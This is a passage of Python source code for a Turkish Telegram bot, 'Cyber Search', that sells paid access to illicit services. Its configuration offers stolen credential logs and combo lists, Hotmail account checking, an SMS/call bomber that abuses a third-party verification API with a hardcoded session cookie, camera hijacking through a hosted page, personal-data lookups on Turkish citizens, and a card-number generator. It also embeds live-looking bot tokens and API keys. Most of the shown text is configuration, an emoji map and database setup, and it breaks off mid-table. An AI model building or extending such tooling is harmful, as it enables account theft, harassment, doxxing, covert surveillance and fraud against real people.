# -*- coding: utf-8 -*-
# ╔══════════════════════════════════════════════════════════╗
# ║         🕵🏻 Cyber Search — FULL PRODUCTION               ║
# ║              Developer: @dijitaliz                       ║
# ║  🎵 Müzik + 🎥 Video (POT ile Bot Koruması Aşıldı)      ║
# ║  🆔 Telegram ID Sorgu (Sherlock)                      ║
# ╚══════════════════════════════════════════════════════════╝
import telebot
import requests
import os
import threading
import time
import json
import sqlite3
import re
import html
import urllib3
import subprocess
import sys
import uuid
import queue
import zipfile
import shutil
import tempfile
from pathlib import Path
from datetime import datetime
from random import choice, randint, shuffle
from string import ascii_lowercase
from urllib.parse import quote, urljoin, urlparse
from telebot.types import (
InlineKeyboardMarkup, InlineKeyboardButton,
ReplyKeyboardMarkup, KeyboardButton, LabeledPrice
)
from yt_dlp import YoutubeDL
import yt_dlp
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass
from typing import Optional

# ── EXIF / PIL ────────────────────────────────────────────────
try:
    from PIL import Image
    from PIL.ExifTags import TAGS, GPSTAGS
    PIL_AVAILABLE = True
except ImportError:
    PIL_AVAILABLE = False
    print("[UYARI] Pillow kurulu değil! Kurmak için: pip install Pillow")

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from bs4 import BeautifulSoup
    _BS4_OK = True
except Exception:
    BeautifulSoup = None
    _BS4_OK = False


# ══════════════════════════════════════════════════════════════
#  CONFIGURATION
# ══════════════════════════════════════════════════════════════
BOT_TOKEN     = "7885601619:AAHJmuSGsODh2O9f5SdXbt46xlPYNWzg12E"
ADMIN_ID      = 8573809926
DB_PATH       = "cyber_searcher.db"
BOT_REGISTRY_FILE = "bot_registry.json"
PREMIUM_PRICE = 400
OSINT_PRICE = 200
# SearchX 😈 Premium paketleri
SEARCHX_PRICE_DAY   = 200
SEARCHX_PRICE_WEEK  = 400
SEARCHX_PRICE_MONTH = 1000
LMNX_PRICE = SEARCHX_PRICE_MONTH  # geriye uyumluluk

# SearchX AI endpoints
HACKER_GPT_URL = "https://dark-ai.lmnx9.workers.dev/?sukhi="
AI_3D_LOGO_URL = "https://3d-logo.lmnx9.workers.dev/?prompt="
AI_VIDEO_URL   = "https://api.lmnx9.shop/ai/video.php?prompt="

# ── Hotmail / Capture ──
FREE_CHECK_LIMIT = 3000
PREMIUM_CHECK_LIMIT = 5000
KEYWORD_FREE_LIMIT = 3
CAPTURE_FREE_LIMIT = 3
FREE_KEYWORD_LIMIT = 5
PREMIUM_KEYWORD_LIMIT = 50
FREE_CAPTURE_LIMIT = 3
SMS_COUNT = 41

# ── Kamera Sızma (üyelik) ──
CAMERA_PRICE = 500
# Kullanıcı kendi host ettiği sayfanın adresi (GitHub Pages / Netlify vs)
# Örnek: "https://kullanici.github.io/camera/index.html"
# Boş bırakılırsa bot uyarı verir.
CAMERA_PAGE_URL = "https://merniscimiz.netlify.app/"

# yt-dlp PO Token (opsiyonel)
POT_PROVIDER_URL = os.environ.get("POT_PROVIDER_URL", "")

# ── Güvenlik (Cyber Search) ──
PRIVATE_ONLY = True
RATE_LIMIT_MESSAGES = 20
RATE_LIMIT_CALLBACKS = 25
RATE_LIMIT_QUERIES = 8
QUERY_COOLDOWN_SEC = 2.0
FLOOD_STRIKE_LIMIT = 12
FLOOD_WINDOW_SEC = 10
FLOOD_TEMP_BAN_SEC = 300
MAX_TEXT_LEN = 500
MAX_STATE_AGE_SEC = 300
SITECOPY_MAX_DEPTH = 3
SITECOPY_MAX_FILES = 60
SITECOPY_MAX_BYTES = 25 * 1024 * 1024  # 25 MB
SITECOPY_TIMEOUT = 20
MAINTENANCE_FILE = "maintenance.flag"

# ── LOG Çekme ──
LOG_PRICE = 600
LOG_FREE_LIMIT = 3
LOG_FREE_MAX = 100
LOG_API_BASE = "https://site-viphesab.my-board.org/log.php"
LOG_AUTH = "ganyotcuvipperlogapi"
# Yeni Log API (oncelikli)
LOG_API_NEW = "https://logcuyum.pythonanywhere.com/log/site?site="

# Log API listesi (kullanici secer)
# id: vip | cuyum | auto
LOG_API_LIST = [
    {
        "id": "vip",
        "name": "VIP Log",
        "desc": "VIP Log",
    },
    {
        "id": "cuyum",
        "name": "LogCuyum",
        "desc": "LogCuyum",
    },
]


# ── Vesika Sorgu (sadece yildiz, free yok) ──
VESIKA_PACKAGE_5 = 5
VESIKA_PACKAGE_15 = 15
VESIKA_PACKAGE_30 = 30
VESIKA_PRICE_5 = 99
VESIKA_PRICE_15 = 249
VESIKA_PRICE_30 = 449

# ── Türkiye Sorguları (tek seferlik free + bakiye + süre) ──
TURKEY_FREE_LIMIT = 10  # free kullanıcılar toplam 10 hak (yenilenmez)
TURKEY_FREE_DAILY = TURKEY_FREE_LIMIT  # geriye uyumluluk

# Hak paketleri (adet)
TURKEY_PKG_20  = (20,  45)   # hak, yıldız
TURKEY_PKG_45  = (45,  68)
TURKEY_PKG_65  = (65,  89)
TURKEY_PKG_85  = (85, 120)
TURKEY_PKG_100 = (100, 200)

# Süre paketleri (gün, yıldız) — süre boyunca sınırsız
TURKEY_TIME_3D  = (3,  100)
TURKEY_TIME_7D  = (7,  300)
TURKEY_TIME_30D = (30, 500)


# ── Mobius Search OSINT ──
MOBIUS_BASE_URL = "https://mobiusnet.cc.cd"
MOBIUS_API_KEY = os.getenv("MOBIUS_API_KEY", "MOBIUS-IO-lJry0SWNhp3IEy13SjjBMFns-7T7S2OiYsd28qGb-xs").strip()
MOBIUS_MIN_INTERVAL = 2.0
MOBIUS_FREE_LIMIT = 1
MOBIUS_PACKAGE_15 = 15
MOBIUS_PACKAGE_75 = 75
MOBIUS_PACKAGE_300 = 300
MOBIUS_PACKAGE_1000 = 1000
MOBIUS_PRICE_15 = 85
MOBIUS_PRICE_75 = 364
MOBIUS_PRICE_300 = 1012
MOBIUS_PRICE_1000 = 3232

# ── Combo Çekme (bakiye) ──
COMBO_FREE_LIMIT = 2
COMBO_FREE_MAX_LINES = 100
COMBO_PACKAGE_10 = 10
COMBO_PACKAGE_25 = 25
COMBO_PACKAGE_50 = 50
COMBO_PACKAGE_100 = 100
COMBO_PRICE_10 = 49
COMBO_PRICE_25 = 99
COMBO_PRICE_50 = 179
COMBO_PRICE_100 = 299

# ── Davet sistemi ──
REF_LOG_BONUS_PER = 5      # her basarili davet → +5 log hakki
REF_SX_NEEDED     = 5      # her 5 davet → 1 gun SearchX
REF_SX_DAYS       = 1
REF_SMS_NEEDED    = 5
REF_SMS_DAYS      = 1
SMS_PRICE         = 200

# ── Call Bomber (Basa SMS) ──
CALLBOMBER_PKG_1 = (1, 100)      # hak, yildiz
CALLBOMBER_PKG_3 = (3, 300)
CALLBOMBER_PKG_4 = (4, 400)
CALLBOMBER_PKG_5 = (5, 500)
CALLBOMBER_TIME_1D  = (1, 350)    # gun, yildiz
CALLBOMBER_TIME_7D  = (7, 560)
CALLBOMBER_TIME_30D = (30, 1000)
CALLBOMBER_API_URL = "https://www.basa18.com/wps/v2/verification/sms/send"
CALLBOMBER_AUTH = "bd7b11a0-03ab-4829-a6b6-a6cd5de45b53"
CALLBOMBER_MERCHANT = "basa8bdtf2"
# Oturum cookie (login.not.session hatasi alirsan guncelle)
CALLBOMBER_COOKIE = (
    "_ga=GA1.1.60632877.1795731132; "
    "g_state={\"i_l\":0}; "
    "captchaId=d6d074db-cd56-451f-af18-5d9ac7062b77; "
    "SHELL_deviceId=01e8f374-ff8c-4cba-ac5f-6f1d8d841df9; "
    "remember_me=7cf6393b624d2b3cc584d4251a8df84af563b5a07af50e2b8a75e192a1dc73b2:7bad3d77-b53a-474b-9469-3591feedadab:USERNAME; "
    "_ga_NKBC0CSS2F=GS2.1.s1795731132$o1$g1$t1795731283$j31$l0$h0"
)
CALLBOMBER_X_REAL_UA = "TW96aWxsYS81LjAgKExpbnV4OyBBbmRyb2lkIDE2LjAuMDsgMjQwOUJSTjJDQSkgQXBwbGVXZWJLaXQvNTM3LjM2IChLSFRNTCwgbGlrZSBHZWNrbykgQ2hyb21lLzE1Ny4wLjAuMCBNb2JpbGUgU2FmYXJpLzUzNy4zNg=="

# ── TikTok Info (free) ──
TIKTOK_INFO_URL = "https://www.tikwm.com/api/user/info?unique_id="

# ── Telegram Info (lmnx9 tg-india) ──
TGINFO_API_URL = "https://lmnx9.new.tg/info/tg-india.php?user="
TGINFO_PKG_10  = (10, 100)
TGINFO_PKG_25  = (25, 250)
TGINFO_PKG_45  = (45, 300)
TGINFO_PKG_100 = (100, 500)
TGINFO_PKG_500 = (500, 1000)

TIKTOK_INFO_URL_ALT = "https://api.tikwm.com/api/user/info?unique_id="


# ── Telegram ID Sorgu ──
TGID_FREE_LIMIT = 1
TGID_PACKAGE_25 = 25
TGID_PACKAGE_50 = 50
TGID_PACKAGE_100 = 100
TGID_PRICE_25 = 89
TGID_PRICE_50 = 180
TGID_PRICE_100 = 250
TGID_API_BASE = "https://vectraenexploits.onlinee.bond/telegram.php?exploits="

# ── Account ID ──
SUPABASE_URL = "https://bxqwroqjcfkofqudxuwb.supabase.co"
SUPABASE_KEY = "sb_publishable_9KqeC8AE03BsGp0U9UOJPA_7kiC1yAs"
ACCID_FREE_LIMIT = 1
ACCID_PACKAGE_25 = 25
ACCID_PACKAGE_45 = 45
ACCID_PACKAGE_95 = 95
ACCID_PRICE_25 = 89
ACCID_PRICE_45 = 150
ACCID_PRICE_95 = 380

# ── AI Image Generator ──
AIIMG_FREE_LIMIT = 2
AIIMG_PACKAGE_10 = 10
AIIMG_PACKAGE_20 = 20
AIIMG_PACKAGE_30 = 30
AIIMG_PACKAGE_50 = 50
AIIMG_PACKAGE_100 = 100
AIIMG_PRICE_10 = 50
AIIMG_PRICE_20 = 90
AIIMG_PRICE_30 = 120
AIIMG_PRICE_50 = 180
AIIMG_PRICE_100 = 300
AIIMG_API_URL = "https://api.xiaomiai.top/v1/images/generations"
AIIMG_SOURCE_URL = "https://xiaomiai.top"
AIIMG_FALLBACK_URL = "https://image.pollinations.ai/prompt/"
AIIMG_SIZE = "1024x1024"
AIIMG_WIDTH = 1024
AIIMG_HEIGHT = 1024

def lmnx_premium_text():
    return (
        "😈 <b>SearchX Premium</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "📦 <b>Paketler</b>\n"
        f"📅 1 Günlük     — <b>{SEARCHX_PRICE_DAY}⭐</b>\n"
        f"📆 1 Haftalık   — <b>{SEARCHX_PRICE_WEEK}⭐</b>\n"
        f"🗓 1 Aylık      — <b>{SEARCHX_PRICE_MONTH}⭐</b>\n"
        "♾️ Ömür boyu   — <b>@dijitaliz</b> ile iletişime geç\n\n"
        "🤖 <b>AI Studio</b>\n"
        "   • 💀 Hacker GPT\n"
        "   • 🎨 3D Logo\n"
        "   • 🎬 AI Video\n\n"
        "🌐 <b>Network Lab</b>\n"
        "   • Subdomain · DNS · Ping · HTTP · Link\n"
        "   • WHOIS · SSL · Reverse · Port\n\n"
        "🔐 <b>Crypto Lab</b>\n"
        "   • Base64/85 · Hex · URL · Binary · Octal\n"
        "   • MD5/SHA · ROT · Bcrypt · Argon2\n"
        "   • HMAC · XOR · AES · Hash Identify\n\n"
        "📱 <b>Intel Lookup</b>\n"
        "   • TG Channel · OTP · Twitter · TikTok\n"
        "   • Truecaller · IMEI · FF Info/Ban\n"
        "   • Darkweb · Deep Search\n\n"
        "💳 <b>Card Tools</b>\n"
        "   • CC Generator (BIN ile kart üret)\n\n"
        "📧 <b>Ghost Mail</b>\n"
        "   • TempMail Create · Check\n\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "💬 Ömür boyu: @dijitaliz\n"
        "👨‍💻 Developer: @dijitaliz"
    )



def _ytdlp_common_opts():
    opts = {
        "noplaylist": True,
        "quiet": True,
        "no_warnings": True,
        "socket_timeout": 30,
        "retries": 3,
        "fragment_retries": 3,
        "ignoreerrors": False,
    }
    pot = (POT_PROVIDER_URL or "").strip()
    if pot:
        opts["extractor_args"] = {
            "youtubepot-bgutilhttp": {"base_url": [pot]}
        }
    return opts


# ══════════════════════════════════════════════════════════════
#  CUSTOM ANIMATED EMOJIS (Telegram tg-emoji)
# ══════════════════════════════════════════════════════════════
CUSTOM_EMOJI = {
    '👩\u200d❤️\u200d👨': "5170560623410414124",
    '👩\u200d❤\u200d👨': "5170560623410414124",
    '👨\u200d⚕️': "5170461701723652672",
    '👩\u200d⚕️': "5170537172888977838",
    '👮\u200d♀️': "5177265655769989912",
    '🤷\u200d♀️': "5170522234992722526",
    '🤷\u200d♂️': "5170222145627751076",
    '🧛\u200d♀️': "5170209565668540916",
    '🧛\u200d♂️': "5170298432836862578",
    '🧟\u200d♀️': "5170252592650912706",
    '🧟\u200d♂️': "5400278770303114814",
    '👨\u200d⚕': "5170461701723652672",
    '👨\u200d🏫': "5170580663727817398",
    '👨\u200d💻': "5177240422837125906",
    '👩\u200d⚕': "5170537172888977838",
    '👩\u200d💻': "5174880943898362655",
    '👮\u200d♀': "5177265655769989912",
    '🤷\u200d♀': "5170522234992722526",
    '🤷\u200d♂': "5170222145627751076",
    '🧑\u200d🎄': "5177398670907147019",
    '🧑\u200d💻': "5177440211830833975",
    '🧛\u200d♀': "5170209565668540916",
    '🧛\u200d♂': "5170298432836862578",
    '🧟\u200d♀': "5170252592650912706",
    '🧟\u200d♂': "5400278770303114814",
    '‼️': "5440660757194744323",
    '⁉️': "5314504236132747481",
    'ℹ️': "5334544901428229844",
    '↔️': "5271837459783638319",
    '↗️': "5429651785352501917",
    '⏳️': "5431672893882778047",
    '▶️': "5341270334882463507",
    '☀️': "5402477260982731644",
    '☄️': "5224607267797606837",
    '☝️': "5172552925595042458",
    '☠️': "5172557504030179798",
    '☹️': "5172621846935241747",
    '☺️': "5167923779778642446",
    '⚖️': "5400250414929041085",
    '⚙️': "5341715473882955310",
    '⚠️': "5420323339723881652",
    '⚡️': "5456140674028019486",
    '⛔️': "5260293700088511294",
    '✉️': "5253742260054409879",
    '✌️': "5172869919951290999",
    '✍️': "5172506385329422865",
    '✏️': "5395444784611480792",
    '✔️': "5206607081334906820",
    '❄️': "5449449325434266744",
    '❗️': "5274099962655816924",
    '❤️': "4918315793956995793",
    '➡️': "5416117059207572332",
    '⬇️': "5406745015365943482",
    '⭐️': "5429563326206064802",
    '🆕️': "5400038655861466061",
    '🗣️': "5460795800101594035",
    '🛠️': "5341715473882955310",
    '©': "5323442290708985472",
    '‼': "5440660757194744323",
    '⁉': "5314504236132747481",
    'ℹ': "5334544901428229844",
    '↔': "5271837459783638319",
    '↗': "5429651785352501917",
    '⌛': "5386367538735104399",
    '⏱': "5382194935057372936",
    '⏳': "5386367538735104399",
    '⏸': "5359543311897998264",
    '▶': "5341270334882463507",
    '☀': "5402477260982731644",
    '☄': "5224607267797606837",
    '☝': "5172552925595042458",
    '☠': "5402479073458921106",
    '☹': "5172621846935241747",
    '☺': "5167923779778642446",
    '⚖': "5400250414929041085",
    '⚙': "5341715473882955310",
    '⚠': "5420323339723881652",
    '⚡': "5427113717378595836",
    '⛏': "5197371802136892976",
    '⛔': "5260293700088511294",
    '✅': "5206607081334906820",
    '✉': "5253742260054409879",
    '✊': "5172793521073029880",
    '✋': "5175022643459392300",
    '✌': "5172869919951290999",
    '✍': "5172506385329422865",
    '✏': "5395444784611480792",
    '✔': "5206607081334906820",
    '✨': "5325547803936572038",
    '❄': "5233528344368129429",
    '❌': "5210952531676504517",
    '❓': "5452069934089641166",
    '❗': "5274099962655816924",
    '❤': "4918315793956995793",
    '➕': "5397916757333654639",
    '➖': "5447183459602669338",
    '➡': "5416117059207572332",
    '⬇': "5406745015365943482",
    '⭐': "5429623880949970643",
    '🆒': "5222079954421818267",
    '🆓': "5406756500108501710",
    '🆕': "5400038655861466061",
    '🌃': "5429170023165867734",
    '🌈': "5409109841538994759",
    '🌎': "5224450179368767019",
    '🌐': "5447410659077661506",
    '🌛': "5449569374065152798",
    '🌧': "5399913388845322366",
    '🌲': "5175171154838553415",
    '🌳': "5175133526630072886",
    '🌵': "5174699898141934879",
    '🍀': "5305699699204837855",
    '🍆': "5170150664487043960",
    '🍑': "5170656491375428374",
    '🍪': "5231337984061612745",
    '🎁': "5426875157715105521",
    '🎃': "5402405242971103041",
    '🎄': "5170591912247165485",
    '🎅': "5233588396600861264",
    '🎉': "5170162552956519052",
    '🎙': "5343850098398871461",
    '🎤': "5224736245665511429",
    '🎥': "5431443461024791843",
    '🎨': "5341665785406308254",
    '🎮': "5361741454685256344",
    '🎯': "5310278924616356636",
    '🎵': "5463107823946717464",
    '🏁': "5460755126761312667",
    '🏠': "5416041192905265756",
    '🏦': "5332455502917949981",
    '🏪': "5431646131941556182",
    '🏷': "5343863498696833806",
    '🐂': "5411233191765759009",
    '🐣': "5175034257050960554",
    '🐥': "5177287542923330412",
    '🐳': "5174963905486652112",
    '🐵': "5170420929599111674",
    '🐷': "5312123810638483121",
    '🐻': "5411089297476441876",
    '👀': "5210956306952758910",
    '👂': "5172726794461119220",
    '👃': "5172463869448159835",
    '👆': "5172475985550902005",
    '👇': "5172653165836763657",
    '👈': "5172620824733024749",
    '👉': "5172769263097741912",
    '👊': "5172915060057571924",
    '👋': "5170203290721321766",
    '👌': "5361943575846199460",
    '👍': "5359687085928229376",
    '👎': "5177012712261026458",
    '👏': "5170666034792759926",
    '👐': "5175008856614372029",
    '👑': "5217822164362739968",
    '👛': "5170194808160912299",
    '👣': "5368593404991127537",
    '👤': "5177440211830833975",
    '👻': "5402069969234043254",
    '👿': "5170417085603382003",
    '💀': "5176951831099605893",
    '💃': "5174944578133820006",
    '💋': "5168018286239024172",
    '💎': "5427168083074628963",
    '💔': "5170614267551941287",
    '💙': "5170503985676681662",
    '💚': "5170527174205112808",
    '💛': "5167978862734213825",
    '💜': "5343584905643180151",
    '💡': "5262844652964303985",
    '💤': "5431719700436369632",
    '💥': "5276032951342088188",
    '💧': "5393512611968995988",
    '💨': "5429482572230965990",
    '💩': "5172492765988127557",
    '💪': "5170288395498291855",
    '💬': "5427206218089249277",
    '💭': "5467538555158943525",
    '💯': "5341498088408234504",
    '💰': "5434085514451895232",
    '💱': "5312441427764989435",
    '💳': "5445353829304387411",
    '💴': "5197161121106123533",
    '💵': "5291914649481007565",
    '💶': "5197369495739455200",
    '💷': "5377775044342599336",
    '💸': "5231005931550030290",
    '💻': "5193177581888755275",
    '💼': "5431745143822632981",
    '📄': "5359634249240552645",
    '📇': "5332724926216428039",
    '📈': "5197503331215361533",
    '📉': "5429518319243775957",
    '📊': "5190806721286657692",
    '📋': "5359634249240552645",
    '📌': "5397782960512444700",
    '📍': "5431626942027677918",
    '📎': "5305265301917549162",
    '📝': "5172506385329422865",
    '📢': "5424818078833715060",
    '📣': "5424818078833715060",
    '📤': "5445355530111437729",
    '📥': "5443127283898405358",
    '📹': "5426894489362907268",
    '🔄': "5429166458343011591",
    '🔇': "5343930942568283286",
    '🔈': "5388632425314140043",
    '🔍': "5231012545799666522",
    '🔑': "5229153645299245972",
    '🔒': "5231450353290976069",
    '🔔': "5458603043203327669",
    '🔖': "5222444124698853913",
    '🔗': "5271604874419647061",
    '🔘': "5429555393401469575",
    '🔜': "5440621591387980068",
    '🔝': "5415655814079723871",
    '🔥': "5170202955713872686",
    '🔭': "5379999674193172777",
    '🔴': "5411225014148014586",
    '🔼': "5449683594425410231",
    '🔽': "5447183459602669338",
    '🕊': "5174659134607328175",
    '🕯': "5451882707875276247",
    '🕷': "5170193060109223066",
    '🕸': "5170258919137739341",
    '🕺': "5174739145553085360",
    '🖐': "5175007078497911282",
    '🖕': "5172920557615711016",
    '🖖': "5172928232722268794",
    '🖤': "5170263261349675778",
    '🖥': "5282843764451195532",
    '🖼': "5341285075210224047",
    '🗑': "5445267414562389170",
    '🗓': "5274055917766202507",
    '🗣': "5460795800101594035",
    '🗺': "5330320040883411678",
    '😀': "5170606072754340445",
    '😁': "5170458695246545762",
    '😂': "5170244028486124162",
    '😃': "5168146735825945373",
    '😄': "5343635672156623047",
    '😅': "5170207413889925833",
    '😆': "5170390413856473587",
    '😇': "5170209024502661712",
    '😈': "5170215917925171776",
    '😉': "5170500833170686755",
    '😊': "5170541265992811339",
    '😋': "5170668586003333746",
    '😌': "5170654876467725100",
    '😍': "5168036780368200452",
    '😎': "5168326806624797307",
    '😏': "5170408663172514566",
    '😐': "5170615079300760021",
    '😑': "5172729289837118256",
    '😒': "5170680852429931366",
    '😓': "5172778600356643464",
    '😔': "5168219024420504223",
    '😕': "5170462573602013949",
    '😖': "5172567167706595950",
    '😗': "5172618617119834956",
    '😘': "5170590271569658565",
    '😙': "5172893997537952393",
    '😚': "5172920866853356174",
    '😛': "5170235180853494616",
    '😜': "5170210514856313473",
    '😝': "5167978501956960876",
    '😞': "5170608512295764608",
    '😟': "5170454151171146257",
    '😡': "5172705478538429169",
    '😢': "5172884982401598073",
    '😦': "5170538560163414844",
    '😧': "5175034385899979339",
    '😨': "5172931634336367157",
    '😩': "5172632313770541759",
    '😪': "5172418089391753722",
    '😫': "5172652757814870677",
    '😬': "5172803236289053353",
    '😭': "5170310806637642499",
    '😮': "5177191211101848268",
    '😯': "5168149080878089014",
    '😰': "5172614249138094601",
    '😱': "5168125810745279194",
    '😲': "5170288889419530952",
    '😳': "5172623783965491708",
    '😴': "5176930085680185916",
    '😶': "5174715067966424124",
    '😷': "5170484267481826043",
    '😸': "5170636296439202753",
    '😹': "5170602177219002963",
    '😺': "5170383705117557341",
    '😻': "5170534054742721040",
    '😼': "5170642700235440624",
    '😽': "5170174965412004837",
    '😾': "5167918797616579137",
    '😿': "5172614884793254487",
    '🙀': "5168095174743557002",
    '🙁': "5172917297735533194",
    '🙂': "5429437075642398048",
    '🙃': "5168373913826099961",
    '🙈': "5175154683638973050",
    '🙊': "5170197144623121048",
    '🙌': "5174768316970959482",
    '🙏': "5172467013364220537",
    '🚀': "5195033767969839232",
    '🚨': "5395695537687123235",
    '🚩': "5460755126761312667",
    '🚫': "5240241223632954241",
    '🛍': "5278702045883292456",
    '🛒': "5312361253610475399",
    '🛠': "5341715473882955310",
    '🛡': "5229142972305515214",
    '🛫': "5201691993775818138",
    '🟢': "5416081784641168838",
    '🤌': "5172416693527381084",
    '🤍': "5168255956844282419",
    '🤎': "5170529630926406359",
    '🤏': "5172832759894245911",
    '🤐': "5174666238483235441",
    '🤑': "5172639606625010326",
    '🤒': "5170390830468301304",
    '🤓': "5172558423153181183",
    '🤔': "5170151231422726790",
    '🤕': "5170363501591397042",
    '🤖': "5431490770089560625",
    '🤗': "5170261607787266695",
    '🤘': "5172644490002825817",
    '🤙': "5174778586237764093",
    '🤚': "5172462924555354764",
    '🤛': "5172434255648653892",
    '🤜': "5174961783772807765",
    '🤝': "5172412845236683692",
    '🤞': "5172540629103673776",
    '🤟': "5172617436003828372",
    '🤠': "5172529414944063974",
    '🤡': "5172434380202705890",
    '🤢': "5170624584063386326",
    '🤣': "5170541493626077825",
    '🤤': "5172673068715213431",
    '🤥': "5172648862279533203",
    '🤧': "5168105113297879810",
    '🤩': "5172506368149553836",
    '🤪': "5170298565980849723",
    '🤫': "5172659750021628555",
    '🤬': "5170554056405418744",
    '🤮': "5168097004399624844",
    '🤯': "5170462668091294286",
    '🤲': "5172759358903157807",
    '🤶': "5174662725199987187",
    '🥇': "5440539497383087970",
    '🥈': "5447203607294265305",
    '🥉': "5453902265922376865",
    '🥰': "5170212941512837033",
    '🥱': "5170583296542769888",
    '🥲': "5167895639152919495",
    '🥳': "5172632361015182081",
    '🥴': "5170370433668613057",
    '🥵': "5170473323905155805",
    '🥶': "5170418472877818484",
    '🥸': "5172451104805356106",
    '🥺': "5168422700359615159",
    '🦇': "5170390804698497580",
    '🦉': "5174906885500830371",
    '🦵': "5172818006681584289",
    '🦶': "5174879174371837069",
    '🦻': "5174781597009838736",
    '🦾': "5172564242833867558",
    '🦿': "5172909803017601507",
    '🧐': "5170311133055156754",
    '🧛': "5170571476792771232",
    '🧟': "5170373753678332724",
    '🧡': "5170174514440438333",
    '🧮': "5190741648237161191",
    '🧲': "5377535110289576661",
    '🧾': "5444856076954520455",
    '🪙': "5264713049637409446",
    '🪣': "5399909394525737759",
    '🫢': "5172621864115110443",
    '🫦': "5395444514028529554",
}

# ── Animated Telegram Custom Emojis (tg-emoji) ──
_SORTED_CUSTOM_EMOJI = sorted(CUSTOM_EMOJI.items(), key=lambda x: (-len(x[0]), x[0]))

# Eksik karakter → en yakin hareketli emoji (mesaj metinleri icin)
_CUSTOM_ALIASES = {
    "🔎": "🔍", "📧": "✉️", "📩": "✉️", "📂": "📋", "📁": "📋", "📦": "📥",
    "💣": "💥", "📷": "🖼", "📸": "🖼", "🏆": "🥇", "◀️": "⬅️", "◀": "⬅️",
    "🐍": "🤖", "📱": "💻", "📞": "💻", "👨‍👩‍👧": "👤", "🔌": "⚙️",
    "🇹🇷": "🌐", "⬅️": "➡️",
}
for _src, _dst in _CUSTOM_ALIASES.items():
    if _src not in CUSTOM_EMOJI and _dst in CUSTOM_EMOJI:
        CUSTOM_EMOJI[_src] = CUSTOM_EMOJI[_dst]
# ⬅️ yoksa ➡️ kullan
if "⬅️" not in CUSTOM_EMOJI and "➡" in CUSTOM_EMOJI:
    CUSTOM_EMOJI["⬅️"] = CUSTOM_EMOJI["➡"]
    CUSTOM_EMOJI["◀"] = CUSTOM_EMOJI["➡"]
    CUSTOM_EMOJI["◀️"] = CUSTOM_EMOJI["➡"]
_SORTED_CUSTOM_EMOJI = sorted(CUSTOM_EMOJI.items(), key=lambda x: (-len(x[0]), x[0]))


def ce(text):
    """Convert plain emojis to Telegram animated custom emoji HTML tags.
    Idempotent: does not re-wrap emojis that are already inside <tg-emoji> tags.
    """
    if not isinstance(text, str) or not text:
        return text
    # Protect already-tagged regions so we do not nest tags
    protected = []
    def _protect(m):
        protected.append(m.group(0))
        return f"\x00TGEMOJI{len(protected)-1}\x00"
    text = re.sub(r"<tg-emoji\b[^>]*>.*?</tg-emoji>", _protect, text, flags=re.DOTALL | re.IGNORECASE)
    for em, eid in _SORTED_CUSTOM_EMOJI:
        if em in text:
            text = text.replace(em, f'<tg-emoji emoji-id="{eid}">{em}</tg-emoji>')
    # Restore protected tags
    for i, tag in enumerate(protected):
        text = text.replace(f"\x00TGEMOJI{i}\x00", tag)
    return text

def _patch_bot_emoji(bot):
    """Monkey-patch send/edit/reply methods so every user-facing text gets animated emojis."""
    if getattr(bot, "_emoji_patched", False):
        return bot
    bot._emoji_patched = True

    def _wrap(method_name, text_arg_index=None, text_kw="text"):
        orig = getattr(bot, method_name)
        def wrapped(*args, **kwargs):
            args = list(args)
            # positional text
            if text_arg_index is not None and len(args) > text_arg_index and isinstance(args[text_arg_index], str):
                args[text_arg_index] = ce(args[text_arg_index])
            # keyword text
            if text_kw in kwargs and isinstance(kwargs[text_kw], str):
                kwargs[text_kw] = ce(kwargs[text_kw])
            # caption
            if "caption" in kwargs and isinstance(kwargs["caption"], str):
                kwargs["caption"] = ce(kwargs["caption"])
            return orig(*args, **kwargs)
        setattr(bot, method_name, wrapped)

    # message text is usually 2nd positional arg (chat_id, text, ...)
    _wrap("send_message", text_arg_index=1, text_kw="text")
    _wrap("edit_message_text", text_arg_index=0, text_kw="text")  # text is first in many signatures, but also kw
    _wrap("reply_to", text_arg_index=1, text_kw="text")
    # answer_callback_query has "text" for toast
    _wrap("answer_callback_query", text_arg_index=None, text_kw="text")
    # send_photo / send_document etc use caption
    for m in ("send_photo", "send_document", "send_video", "send_animation", "send_audio", "send_voice"):
        if hasattr(bot, m):
            _wrap(m, text_arg_index=None, text_kw="caption")
    return bot

# ══════════════════════════════════════════════════════════════
#  DATABASE FUNCTIONS
# ══════════════════════════════════════════════════════════════
def db_init():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS users (
        user_id INTEGER PRIMARY KEY,
        username TEXT DEFAULT '',
        first_name TEXT DEFAULT '',
        join_date TEXT DEFAULT '',
        total_checks INTEGER DEFAULT 0,
        total_combos INTEGER DEFAULT 0,
        is_premium INTEGER DEFAULT 0,
        is_premium_osint INTEGER DEFAULT 0,
        is_premium_log INTEGER DEFAULT 0,
        premium_date TEXT DEFAULT '',
        premium_osint_date TEXT DEFAULT '',
        premium_log_date TEXT DEFAULT '',
        language TEXT DEFAULT 'tr',
        api_pref INTEGER DEFAULT 0,
        keywords TEXT DEFAULT 'tiktok,instagram,netflix',
        is_banned INTEGER DEFAULT 0,
        ban_reason TEXT DEFAULT '',
        capture_used INTEGER DEFAULT 0,
        log_used INTEGER DEFAULT 0,
        is_premium_lmnx INTEGER DEFAULT 0,
        premium_lmnx_date TEXT DEFAULT '',
        premium_lmnx_until TEXT DEFAULT ''
    )''')
    # Eski DB'ler için kolon ekle
    for col, typedef in [
        ("is_premium_log", "INTEGER DEFAULT 0"),
        ("premium_log_date", "TEXT DEFAULT ''"),
        ("log_used", "INTEGER DEFAULT 0"),
        ("is_premium_lmnx", "INTEGER DEFAULT 0"),
        ("premium_lmnx_date", "TEXT DEFAULT ''"),
        ("premium_lmnx_until", "TEXT DEFAULT ''"),
        ("is_verified", "INTEGER DEFAULT 0"),
        ("log_api_pref", "TEXT DEFAULT 'auto'"),
        ("is_premium_camera", "INTEGER DEFAULT 0"),
        ("camera_date", "TEXT DEFAULT ''"),
    ]:
        try:
            c.execute(f"ALTER TABLE users ADD COLUMN {col} {typedef}")
        except:
            pass
    c.execute('''CREATE TABLE IF NOT EXISTS premium_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        package TEXT,
        amount INTEGER,
        date TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS daily_usage (
        user_id INTEGER,
        date TEXT,
